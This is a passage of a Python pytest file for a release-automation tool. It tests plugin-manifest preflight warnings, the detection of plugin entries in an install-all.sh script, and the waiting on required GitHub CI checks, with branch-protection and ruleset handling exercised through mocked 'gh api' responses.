def test_preflight_warns_when_prior_tag_still_carries_dev_name(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """A prior tag whose manifest never got swapped to prod warns loudly.

    ``_make_pure_plugin_project`` scaffolds ``plugin.json`` with the ``-dev``
    name and never swaps it, so tagging straight off that scaffold models a
    release cut outside the normal Phase 4 plugin-swap flow.
    """
    root = _make_pure_plugin_project(tmp_path)
    d = str(root)
    _git(["tag", "v0.1.0"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    info = detect(root)
    _phase1_preflight(info, dry_run=True)

    out = capsys.readouterr().out
    assert "WARNING" in out
    assert "v0.1.0" in out
    assert "test-dev" in out


def test_preflight_warns_when_prior_tag_version_mismatches(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """A prior tag whose manifest version does not match the tag warns."""
    root = _make_pure_plugin_project(tmp_path)
    d = str(root)
    plugin_json = root / ".claude-plugin" / "plugin.json"
    plugin_json.write_text(
        json.dumps({"name": "test-pkg", "version": "0.0.9"}, indent=2) + "\n"
    )
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "swap to prod at wrong version"], cwd=d)
    _git(["tag", "v0.1.0"], cwd=d)
    _restore_dev_name(root)
    _git(["fetch", "origin"], cwd=d)

    info = detect(root)
    _phase1_preflight(info, dry_run=True)

    out = capsys.readouterr().out
    assert "WARNING" in out
    assert "v0.1.0" in out
    assert "0.0.9" in out


def test_preflight_warns_when_the_prior_tags_manifest_is_not_valid_json(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    root = _make_pure_plugin_project(tmp_path)
    d = str(root)
    plugin_json = root / ".claude-plugin" / "plugin.json"
    good = plugin_json.read_text()
    plugin_json.write_text("{broken")
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "broken manifest"], cwd=d)
    _git(["tag", "v0.1.0"], cwd=d)
    plugin_json.write_text(good)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "fix manifest"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    _phase1_preflight(detect(root), dry_run=True)

    out = _flat(capsys.readouterr().out)
    assert "WARNING" in out
    assert "v0.1.0:.claude-plugin/plugin.json is not valid JSON" in out


# --- pvb: verify finds pure-plugin entries in install-all.sh ---


def test_verify_finds_pure_plugin_in_install_all(tmp_path: Path) -> None:
    """Verify phase finds projects in the 'for plugin in ...' loop."""

    root = _make_release_project(tmp_path)
    d = str(root)

    _git(
        ["remote", "set-url", "origin", "git@github.com:punt-labs/proj.git"],
        cwd=d,
    )

    # Create .github sibling with pure-plugin loop containing this project
    sibling = _make_sibling(
        tmp_path,
        ".github",
        {
            "install-all.sh": (
                '#!/bin/sh\nGH="https://raw.githubusercontent.com/punt-labs"\n'
                "for plugin in prfaq proj z-spec; do\n"
                '  claude plugin install "$plugin@punt-labs"\n'
                "done\n"
            )
        },
    )

    # Verify the regex matches the pure-plugin loop
    iac = (sibling / "install-all.sh").read_text()
    project_name = "proj"

    # The curl-entry regex should NOT match
    curl_match = re.search(
        rf"\$GH/{re.escape(project_name)}/"
        r"([0-9a-fA-F]{7,40})/install\.sh",
        iac,
    )
    assert curl_match is None

    # The pure-plugin loop regex SHOULD match
    plugin_match = re.search(
        rf"for plugin in [^;]*\b{re.escape(project_name)}\b",
        iac,
    )
    assert plugin_match is not None


# --- _wait_for_required_checks ---


def _graphql_checks_response(
    check_nodes: list[dict[str, object]],
    *,
    has_next_page: bool = False,
    base_ref: str = "main",
) -> dict[str, object]:
    """Build a GraphQL response matching the nested structure used by
    ``_wait_for_required_checks``; ``has_next_page`` marks more than one
    page of check contexts, and ``base_ref`` is the pull request's base."""
    return {
        "data": {
            "repository": {
                "pullRequest": {
                    "baseRefName": base_ref,
                    "commits": {
                        "nodes": [
                            {
                                "commit": {
                                    "statusCheckRollup": {
                                        "contexts": {
                                            "pageInfo": {"hasNextPage": has_next_page},
                                            "nodes": check_nodes,
                                        },
                                    },
                                },
                            },
                        ],
                    },
                },
            },
        },
    }


def _graphql_no_required_checks_response() -> dict[str, object]:
    """A GraphQL response whose contexts list is empty.

    Distinct from ``_graphql_checks_response([])`` only in intent — used by
    the "no branch protection" tests where the empty context list represents
    the repo genuinely having no checks configured yet, not a malformed poll.
    """
    return _graphql_checks_response([])


def _protection_argv(owner: str = "punt-labs", repo: str = "punt-kit") -> list[str]:
    """The full ``gh api`` argv of the legacy branch-protection check."""
    return ["gh", "api", f"repos/{owner}/{repo}/branches/main/protection"]


def _ruleset_argv(owner: str = "punt-labs", repo: str = "punt-kit") -> list[str]:
    """The full ``gh api`` argv of the ruleset check."""
    return ["gh", "api", f"repos/{owner}/{repo}/rules/branches/main"]


def _protection_spec(*, protected: bool) -> CompletedProcessSpec:
    """What ``gh api .../branches/main/protection`` returns for each state."""
    if protected:
        return CompletedProcessSpec(
            stdout=json.dumps({"required_status_checks": {"contexts": []}})
        )
    return CompletedProcessSpec(
        returncode=1, stderr="gh: Branch not protected (HTTP 404)"
    )


def _ruleset_spec(*, governed: bool) -> CompletedProcessSpec:
    """What ``gh api .../rules/branches/main`` returns for each state.

    The endpoint returns a JSON array of active rules — non-empty when a
    ruleset governs the branch, empty (never a non-zero exit) when none do.
    """
    rules = [{"type": "required_status_checks"}] if governed else []
    return CompletedProcessSpec(stdout=json.dumps(rules))


def _as_mock(spec: CompletedProcessSpec) -> MagicMock:
    """Render a scripted response as the ``MagicMock`` a fake ``_run`` returns."""
    result = MagicMock()
    result.returncode = spec.returncode
    result.stdout = spec.stdout
    result.stderr = spec.stderr
    return result


def _protection_response(*, protected: bool) -> MagicMock:
    """Build the ``MagicMock`` for a ``gh api .../branches/main/protection`` call."""
    return _as_mock(_protection_spec(protected=protected))


def _ruleset_response(*, governed: bool) -> MagicMock:
    """Build the ``MagicMock`` for a ``gh api .../rules/branches/main`` call."""
    return _as_mock(_ruleset_spec(governed=governed))


def _is_protection_call(cmd: list[str]) -> bool:
    """True if ``cmd`` is the legacy branch-protection ``gh api`` call."""
    return cmd[:2] == ["gh", "api"] and cmd[2].endswith("/protection")


def _is_ruleset_call(cmd: list[str]) -> bool:
    """True if ``cmd`` is the ruleset ``gh api`` call."""
    return cmd[:2] == ["gh", "api"] and cmd[2].endswith("/rules/branches/main")


def _make_fake_clock(*, step: float = 60.0) -> Callable[[], float]:
    """A monotonically increasing fake clock for grace-window tests.

    Each call advances by ``step`` seconds, so a bounded wall-clock window
    (e.g. ``NO_CHECKS_GRACE``) can be crossed in a handful of calls instead
    of the test actually sleeping in real time. Paired with a no-op
    ``time.sleep`` patch, since ``_wait_for_required_checks`` sleeps between
    polls but the fake clock — not real elapsed time — is what the deadline
    checks read.
    """
    state = {"now": 1_000_000.0}

    def _clock() -> float:
        state["now"] += step
        return state["now"]

    return _clock


def test_graphql_no_required_checks_response_shape() -> None:
    """The empty-contexts fixture nests under the same path as a real poll."""
    response = _graphql_no_required_checks_response()
    data = cast("dict[str, object]", response["data"])
    repository = cast("dict[str, object]", data["repository"])
    pull_request = cast("dict[str, object]", repository["pullRequest"])
    commits = cast("dict[str, object]", pull_request["commits"])
    nodes = cast("list[dict[str, object]]", commits["nodes"])
    commit = cast("dict[str, object]", nodes[0]["commit"])
    rollup = cast("dict[str, object]", commit["statusCheckRollup"])
    contexts = cast("dict[str, object]", rollup["contexts"])
    assert contexts["nodes"] == []


def test_protection_response_protected_true() -> None:
    """A protected-repo response reports success with no stderr."""
    result = _protection_response(protected=True)
    assert result.returncode == 0
    assert result.stderr == ""


def test_protection_response_protected_false() -> None:
    """An unprotected-repo response reports the 404 gh emits."""
    result = _protection_response(protected=False)
    assert result.returncode == 1
    assert "404" in result.stderr


def test_wait_for_required_checks_passes_when_all_required_succeed(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Returns immediately when all required checks succeed."""

    check_nodes: list[dict[str, object]] = [
        {
            "name": "lint",
            "isRequired": True,
            "conclusion": "SUCCESS",
            "status": "COMPLETED",
        },
        {
            "name": "Claude Code Review",
            "isRequired": False,
            "conclusion": None,
            "status": "IN_PROGRESS",
        },
    ]

    call_count = 0

    def fake_run(cmd: list[str], **kwargs: object) -> MagicMock:
        nonlocal call_count
        if _is_protection_call(cmd):
            return _protection_response(protected=True)
        if _is_ruleset_call(cmd):
            return _ruleset_response(governed=False)
        call_count += 1
        result = MagicMock()
        result.returncode = 0
        result.stdout = json.dumps(_graphql_checks_response(check_nodes))
        result.stderr = ""
        return result

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    _wait_for_required_checks("gh", "/tmp", 42)
    # One graphql poll — the pre-loop branch-protection and ruleset checks
    # are intercepted separately and are not counted here.
    assert call_count == 1


def test_wait_for_required_checks_fails_on_required_failure(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Calls _fail when a required check fails."""

    check_nodes: list[dict[str, object]] = [
        {
            "name": "test",
            "isRequired": True,
            "conclusion": "FAILURE",
            "status": "COMPLETED",
        },
    ]

    def fake_run(cmd: list[str], **kwargs: object) -> MagicMock:
        result = MagicMock()
        result.returncode = 0
        result.stdout = json.dumps(_graphql_checks_response(check_nodes))
        result.stderr = ""
        return result

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    with pytest.raises(
        ReleaseError, match=r"Required CI checks failed on PR #42: test"
    ):
        _wait_for_required_checks("gh", "/tmp", 42)


def test_wait_for_required_checks_ignores_non_required(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Does not fail when only non-required checks fail."""

    check_nodes: list[dict[str, object]] = [
        {
            "name": "lint",
            "isRequired": True,
            "conclusion": "SUCCESS",
            "status": "COMPLETED",
        },
        {
            "name": "optional",
            "isRequired": False,
            "conclusion": "FAILURE",
            "status": "COMPLETED",
        },
    ]

    def fake_run(cmd: list[str], **kwargs: object) -> MagicMock:
        result = MagicMock()
        result.returncode = 0
        result.stdout = json.dumps(_graphql_checks_response(check_nodes))
        result.stderr = ""
        return result

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    # Should not raise
    _wait_for_required_checks("gh", "/tmp", 42)


def test_wait_for_required_checks_status_context_success(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """StatusContext nodes with state=SUCCESS are treated as passed."""

    check_nodes: list[dict[str, object]] = [
        {
            "context": "deploy/preview",
            "isRequired": True,
            "state": "SUCCESS",
        },
    ]

    def fake_run(cmd: list[str], **kwargs: object) -> MagicMock:
        result = MagicMock()
        result.returncode = 0
        result.stdout = json.dumps(_graphql_checks_response(check_nodes))
        result.stderr = ""
        return result

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    # Should not raise — SUCCESS StatusContext is a pass
    _wait_for_required_checks("gh", "/tmp", 42)


def test_wait_for_required_checks_status_context_error(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """StatusContext nodes with state=ERROR are treated as failures."""

    check_nodes: list[dict[str, object]] = [
        {
            "context": "deploy/preview",
            "isRequired": True,
            "state": "ERROR",
        },
    ]

    def fake_run(cmd: list[str], **kwargs: object) -> MagicMock:
        result = MagicMock()
        result.returncode = 0
        result.stdout = json.dumps(_graphql_checks_response(check_nodes))
        result.stderr = ""
        return result

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    with pytest.raises(
        ReleaseError, match=r"Required CI checks failed on PR #42: deploy/preview"
    ):
        _wait_for_required_checks("gh", "/tmp", 42)


def test_wait_for_required_checks_survives_a_slow_graphql_query(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A TimeoutExpired from one gh api graphql must not abort the poll.

    The loop has a two-hour deadline and models a failed query with a
    five-strikes counter. One slow GitHub response must route into that
    counter — the release still has most of its polling window left —
    rather than escape as a traceback and abort the whole run.
    """

    check_nodes: list[dict[str, object]] = [
        {
            "name": "lint",
            "isRequired": True,
            "conclusion": "SUCCESS",
            "status": "COMPLETED",
        },
    ]

    def _noop_sleep(_seconds: float) -> None:
        return None

    monkeypatch.setattr("time.sleep", _noop_sleep)

    call_count = 0

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        nonlocal call_count
        if _is_protection_call(cmd):
            return _protection_response(protected=True)
        if _is_ruleset_call(cmd):
            return _ruleset_response(governed=False)
        call_count += 1
        if call_count == 1:
            raise subprocess.TimeoutExpired(cmd, 60)
        result = MagicMock()
        result.returncode = 0
        result.stdout = json.dumps(_graphql_checks_response(check_nodes))
        result.stderr = ""
        return result

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    _wait_for_required_checks("gh", "/tmp", 42)
    assert call_count == 2


def test_wait_for_required_checks_fails_after_five_consecutive_timeouts(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Five consecutive timeouts trip the same failure path as five errors.

    The timeout route must not launder a permanently-broken GitHub into an
    infinite retry — routing into consecutive_errors means the existing
    five-strikes ceiling still trips.
    """

    def _noop_sleep(_seconds: float) -> None:
        return None

    monkeypatch.setattr("time.sleep", _noop_sleep)

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        raise subprocess.TimeoutExpired(cmd, 60)

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    with pytest.raises(ReleaseError, match="5 consecutive times"):
        _wait_for_required_checks("gh", "/tmp", 42)


# --- branch-protection fallback ---


def _repo_answering(root: Path, rule: FaultRule) -> GithubRepo:
    """A ``GithubRepo`` whose ``gh api`` call is answered by ``rule``."""
    return GithubRepo(root, ops=_fault_ops(rules=[rule]))


def test_branch_protection_exists_true_on_200(tmp_path: Path) -> None:
    """A 200 from the protection endpoint means the branch is protected."""
    repo = _repo_answering(
        tmp_path,
        FaultRule(match=_protection_argv(), response=_protection_spec(protected=True)),
    )
    assert (
        repo.branch_protection("gh", "punt-labs", "punt-kit", "main").governed is True
    )


def test_branch_protection_exists_false_on_404(tmp_path: Path) -> None:
    """A confirmed 404 means the branch has no protection configured."""
    repo = _repo_answering(
        tmp_path,
        FaultRule(match=_protection_argv(), response=_protection_spec(protected=False)),
    )
    assert (
        repo.branch_protection("gh", "punt-labs", "punt-kit", "main").governed is False
    )


def test_branch_protection_exists_true_on_unrelated_error(tmp_path: Path) -> None:
    """An unrelated failure (rate limit, auth) does not widen the check set."""
    repo = _repo_answering(
        tmp_path,
        FaultRule(
            match=_protection_argv(),
            response=CompletedProcessSpec(
                returncode=1, stderr="gh: API rate limit exceeded"
            ),
        ),
    )
    assert (
        repo.branch_protection("gh", "punt-labs", "punt-kit", "main").governed is True
    )


def test_branch_protection_exists_true_on_timeout(tmp_path: Path) -> None:
    """A hung protection check fails open rather than aborting the release."""
    repo = _repo_answering(
        tmp_path,
        FaultRule(
            match=_protection_argv(),
            raises=subprocess.TimeoutExpired(_protection_argv(), 60),
        ),
    )
    assert (
        repo.branch_protection("gh", "punt-labs", "punt-kit", "main").governed is True
    )


def test_branch_protection_exists_true_on_permission_404(tmp_path: Path) -> None:
    """A 404 without the "branch not protected" marker is treated as protected.

    GitHub's branch-protection REST endpoint 404s when the token lacks
    ``admin:repo`` even for a repo that DOES have protection. Fail-safe
    to protected=True in that case rather than silently widening the
    check set to include informational-only checks the repo excluded.
    """
    repo = _repo_answering(
        tmp_path,
        FaultRule(
            match=_protection_argv(),
            response=CompletedProcessSpec(
                returncode=1, stderr="gh: Not Found (HTTP 404)"
            ),
        ),
    )
    assert (
        repo.branch_protection("gh", "punt-labs", "punt-kit", "main").governed is True
    )


def test_wait_for_required_checks_falls_back_to_all_checks_when_unprotected(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """No branch protection means every check is waited on, not just isRequired."""

    check_nodes: list[dict[str, object]] = [
        {
            "name": "lint",
            "isRequired": False,
            "conclusion": "SUCCESS",
            "status": "COMPLETED",
        },
    ]

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        if cmd[:2] == ["gh", "api"] and cmd[2].endswith("/protection"):
            return _protection_response(protected=False)
        result = MagicMock()
        result.returncode = 0
        result.stdout = json.dumps(_graphql_checks_response(check_nodes))
        result.stderr = ""
        return result

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    # Should not raise — the non-required "lint" check is treated as the
    # pass condition because the repo has no branch protection configured.
    _wait_for_required_checks("gh", "/tmp", 42)


def test_wait_for_required_checks_still_requires_only_required_when_protected(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """On a protected branch, expire the grace window if no required checks attach."""

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        if _is_protection_call(cmd):
            return _protection_response(protected=True)
        if _is_ruleset_call(cmd):
            return _ruleset_response(governed=False)
        result = MagicMock()
        result.returncode = 0
        result.stdout = json.dumps(_graphql_no_required_checks_response())
        result.stderr = ""
        return result

    def _noop_sleep(_seconds: float) -> None:
        return None

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    monkeypatch.setattr("time.sleep", _noop_sleep)
    monkeypatch.setattr("time.time", _make_fake_clock())
    with pytest.raises(ReleaseError, match="No CI checks registered"):
        _wait_for_required_checks("gh", "/tmp", 42)


def test_wait_for_required_checks_warns_once_on_fallback(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """The unprotected-branch warning prints once, not once per poll.

    Branch protection is resolved once before the loop starts, so this is a
    proof of function structure rather than a distinct behavior.
    """

    check_nodes: list[dict[str, object]] = [
        {
            "name": "lint",
            "isRequired": False,
            "conclusion": "SUCCESS",
            "status": "COMPLETED",
        },
    ]

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        if _is_protection_call(cmd):
            return _protection_response(protected=False)
        if _is_ruleset_call(cmd):
            return _ruleset_response(governed=False)
        result = MagicMock()
        result.returncode = 0
        result.stdout = json.dumps(_graphql_checks_response(check_nodes))
        result.stderr = ""
        return result

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    _wait_for_required_checks("gh", "/tmp", 42)

    printed = capsys.readouterr().out
    assert printed.count("No branch protection or ruleset configured") == 1


def test_gh_module_has_no_hardcoded_7200_literal() -> None:
    """gh.py's CI-check deadline must derive from timeouts.CI_WATCH.

    A hardcoded 7200 that happens to equal CI_WATCH today would silently
    drift the moment CI_WATCH changes — this asserts the import, not just
    the current numeric coincidence.
    """

    source = inspect.getsource(gh_mod)
    assert "7200" not in source
    assert "CI_WATCH" in source


def test_wait_for_required_checks_deadline_tracks_ci_watch(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Shrinking ``gh``'s own ``CI_WATCH`` binding actually shortens the wait.

    Proves the deadline is read from the module attribute at call time
    (patchable), not baked in as a literal at import time.
    """

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        if _is_protection_call(cmd):
            return _protection_response(protected=False)
        if _is_ruleset_call(cmd):
            return _ruleset_response(governed=False)
        raise AssertionError("should time out before ever polling checks")

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    monkeypatch.setattr(gh_mod, "CI_WATCH", -1)

    with pytest.raises(ReleaseError, match="Timed out waiting for"):
        _wait_for_required_checks("gh", "/tmp", 42)


# --- ruleset awareness + no-checks grace window ---


def test_has_ruleset_true_when_rules_present(tmp_path: Path) -> None:
    """A non-empty rules array means the branch is ruleset-governed."""
    repo = _repo_answering(
        tmp_path,
        FaultRule(
            match=_ruleset_argv(repo="ethos"), response=_ruleset_spec(governed=True)
        ),
    )
    assert repo.ruleset("gh", "punt-labs", "ethos", "main").governed is True


def test_has_ruleset_false_when_rules_empty(tmp_path: Path) -> None:
    """An empty rules array means no ruleset governs the branch."""
    repo = _repo_answering(
        tmp_path,
        FaultRule(match=_ruleset_argv(), response=_ruleset_spec(governed=False)),
    )
    assert repo.ruleset("gh", "punt-labs", "punt-kit", "main").governed is False


def test_has_ruleset_false_on_error(tmp_path: Path) -> None:
    """A non-zero exit fails safe to "no ruleset", same direction as a timeout."""
    repo = _repo_answering(
        tmp_path,
        FaultRule(
            match=_ruleset_argv(),
            response=CompletedProcessSpec(
                returncode=1, stderr="gh: API rate limit exceeded"
            ),
        ),
    )
    assert repo.ruleset("gh", "punt-labs", "punt-kit", "main").governed is False


def test_ruleset_check_does_not_hit_the_protection_endpoint(tmp_path: Path) -> None:
    """A rule scripted for the protection endpoint cannot answer the ruleset call."""
    repo = _repo_answering(
        tmp_path,
        FaultRule(match=_protection_argv(), response=_protection_spec(protected=True)),
    )
    with pytest.raises(AssertionError, match="unmatched network command"):
        repo.ruleset("gh", "punt-labs", "punt-kit", "main")


def test_wait_for_required_checks_ruleset_governed_no_legacy_warning(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """A ruleset-governed repo with no legacy branch protection is not warned
    about, and required checks are still honored (the ethos main shape).
    """

    check_nodes: list[dict[str, object]] = [
        {
            "name": "lint",
            "isRequired": True,
            "conclusion": "SUCCESS",
            "status": "COMPLETED",
        },
        {
            "name": "Claude Code Review",
            "isRequired": False,
            "conclusion": None,
            "status": "IN_PROGRESS",
        },
    ]

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        if _is_protection_call(cmd):
            return _protection_response(protected=False)
        if _is_ruleset_call(cmd):
            return _ruleset_response(governed=True)
        result = MagicMock()
        result.returncode = 0
        result.stdout = json.dumps(_graphql_checks_response(check_nodes))
        result.stderr = ""
        return result

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    # Should not raise — the ruleset governs, so isRequired narrows to
    # "lint" alone, and the in-progress non-required review is ignored.
    _wait_for_required_checks("gh", "/tmp", 42)

    out = capsys.readouterr().out
    assert "No branch protection or ruleset configured" not in out
    assert "Required CI checks passed: lint" in out


def test_wait_for_required_checks_null_rollup_grace_expiry_names_likely_causes(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A commit that never registers a check fails loudly, not after 2 hours.

    Models a post-release commit carrying [skip ci],
    so ``statusCheckRollup`` stays null on every poll. The fake clock
    crosses ``NO_CHECKS_GRACE`` in a few iterations; the failure names the
    likely causes an operator needs to check.
    """

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        if _is_protection_call(cmd):
            return _protection_response(protected=True)
        if _is_ruleset_call(cmd):
            return _ruleset_response(governed=False)
        result = MagicMock()
        result.returncode = 0
        result.stdout = json.dumps(_graphql_null_rollup_response())
        result.stderr = ""
        return result

    def _noop_sleep(_seconds: float) -> None:
        return None

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    monkeypatch.setattr("time.sleep", _noop_sleep)
    monkeypatch.setattr("time.time", _make_fake_clock())

    with pytest.raises(ReleaseError, match="No CI checks registered") as exc_info:
        _wait_for_required_checks("gh", "/tmp", 42)

    message = str(exc_info.value)
    assert "skip ci" in message
    assert "paths" in message


def test_wait_for_required_checks_governed_no_required_checks_grace_expiry(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Checks registered but none required must not read as "nothing at all".

    Distinct from the null-rollup case: the commit has a real, non-empty
    ``statusCheckRollup`` — a check genuinely ran — but the repo is governed
    and none of the registered checks are marked ``isRequired``. The
    grace-expiry failure must say so, not repeat the "no CI checks
    registered at all" wording that fits the null-rollup case.
    """

    check_nodes: list[dict[str, object]] = [
        {
            "name": "Claude Code Review",
            "isRequired": False,
            "conclusion": "SUCCESS",
            "status": "COMPLETED",
        },
    ]

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        if _is_protection_call(cmd):
            return _protection_response(protected=True)
        if _is_ruleset_call(cmd):
            return _ruleset_response(governed=False)
        result = MagicMock()
        result.returncode = 0
        result.stdout = json.dumps(_graphql_checks_response(check_nodes))
        result.stderr = ""
        return result

    def _noop_sleep(_seconds: float) -> None:
        return None

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    monkeypatch.setattr("time.sleep", _noop_sleep)
    monkeypatch.setattr("time.time", _make_fake_clock())

    with pytest.raises(ReleaseError) as exc_info:
        _wait_for_required_checks("gh", "/tmp", 42)

    message = str(exc_info.value)
    assert "registered" in message
    assert "none are required" in message
    assert "no CI checks registered at all" not in message.lower()


def test_wait_for_required_checks_late_arriving_checks_still_proceed(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Checks that register partway through the grace window still pass.

    Several no-checks polls elapse (well inside ``NO_CHECKS_GRACE``) before
    the check appears — the grace window must not trip on a commit whose
    checks are merely slow to attach, only on one that never gets any.
    """

    check_nodes: list[dict[str, object]] = [
        {
            "name": "lint",
            "isRequired": True,
            "conclusion": "SUCCESS",
            "status": "COMPLETED",
        },
    ]

    calls = 0

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        nonlocal calls
        if _is_protection_call(cmd):
            return _protection_response(protected=True)
        if _is_ruleset_call(cmd):
            return _ruleset_response(governed=False)
        calls += 1
        result = MagicMock()
        result.returncode = 0
        result.stderr = ""
        if calls < 3:
            result.stdout = json.dumps(_graphql_null_rollup_response())
        else:
            result.stdout = json.dumps(_graphql_checks_response(check_nodes))
        return result

    def _noop_sleep(_seconds: float) -> None:
        return None

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    monkeypatch.setattr("time.sleep", _noop_sleep)
    # A small step keeps every poll well inside NO_CHECKS_GRACE (300s) even
    # across several no-checks iterations, unlike the expiry test's clock.
    monkeypatch.setattr("time.time", _make_fake_clock(step=5.0))

    # Should not raise — checks arrive on the third poll, inside the window.
    _wait_for_required_checks("gh", "/tmp", 42)
    assert calls == 3


def _check_node(name: str, *, required: bool, done: bool) -> dict[str, object]:
    """Build one CheckRun node for the required-checks waiter tests."""
    return {
        "name": name,
        "isRequired": required,
        "conclusion": "SUCCESS" if done else None,
        "status": "COMPLETED" if done else "IN_PROGRESS",
    }


def test_wait_for_required_checks_waits_while_other_checks_run(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A required check that starts after slow jobs is waited for, not failed.

    The governed repo requires only ``check``, a job that depends on two test
    jobs, so ``check`` does not exist on the commit until they finish. The
    test jobs run far longer than ``NO_CHECKS_GRACE``; while they are still
    running, the absence of a required check is not a configuration fault.
    """
    names = ("test (ubuntu)", "test (macos)")
    running = [_check_node(n, required=False, done=False) for n in names]
    finished = [_check_node(n, required=False, done=True) for n in names]
    required = _check_node("check", required=True, done=True)
    calls = 0

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        nonlocal calls
        if _is_protection_call(cmd):
            return _protection_response(protected=True)
        if _is_ruleset_call(cmd):
            return _ruleset_response(governed=False)
        calls += 1
        nodes = running if calls <= 8 else [*finished, required]
        result = MagicMock()
        result.returncode = 0
        result.stdout = json.dumps(_graphql_checks_response(nodes))
        result.stderr = ""
        return result

    def _noop_sleep(_seconds: float) -> None:
        return None

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    monkeypatch.setattr("time.sleep", _noop_sleep)
    monkeypatch.setattr("time.time", _make_fake_clock())

    # Eight polls of running test jobs cross the 300s window several times
    # over on the 60s-per-call clock; the release must still proceed.
    _wait_for_required_checks("gh", "/tmp", 42)
    assert calls == 9


def test_wait_for_required_checks_grace_restarts_after_other_checks_finish(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Once every registered check has finished, a missing required check fails.

    Waiting while other checks run must not turn a misnamed required check
    into a two-hour stall: after the running jobs complete with no required
    check among them, the grace window applies and the release fails.
    """
    running = [_check_node("test", required=False, done=False)]
    finished = [_check_node("test", required=False, done=True)]
    calls = 0

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        nonlocal calls
        if _is_protection_call(cmd):
            return _protection_response(protected=True)
        if _is_ruleset_call(cmd):
            return _ruleset_response(governed=False)
        calls += 1
        nodes = running if calls <= 8 else finished
        result = MagicMock()
        result.returncode = 0
        result.stdout = json.dumps(_graphql_checks_response(nodes))
        result.stderr = ""
        return result

    def _noop_sleep(_seconds: float) -> None:
        return None

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    monkeypatch.setattr("time.sleep", _noop_sleep)
    monkeypatch.setattr("time.time", _make_fake_clock())

    with pytest.raises(ReleaseError, match="none are required"):
        _wait_for_required_checks("gh", "/tmp", 42)
    # The window restarted when the last check finished: it did not expire
    # during the eight running polls, and it did expire a few polls later.
    assert 9 < calls < 20


def test_wait_for_required_checks_fails_when_an_optional_check_never_finishes(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A stuck non-required check cannot hold the release for the whole CI watch.

    ``preview`` sits IN_PROGRESS forever (a dead runner, an environment
    awaiting approval) and no check is required. Waiting for running checks
    is bounded by ``REQUIRED_CHECK_APPEAR``: the release fails naming the
    stuck check well before ``CI_WATCH`` would have ended the wait. The
    checks are still running, so the failure says so and points at them,
    not at the required-checks configuration.
    """
    nodes = [
        _check_node("preview", required=False, done=False),
        _check_node("lint", required=False, done=True),
    ]
    calls = 0
    clock = _make_fake_clock()
    start = clock()

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        nonlocal calls
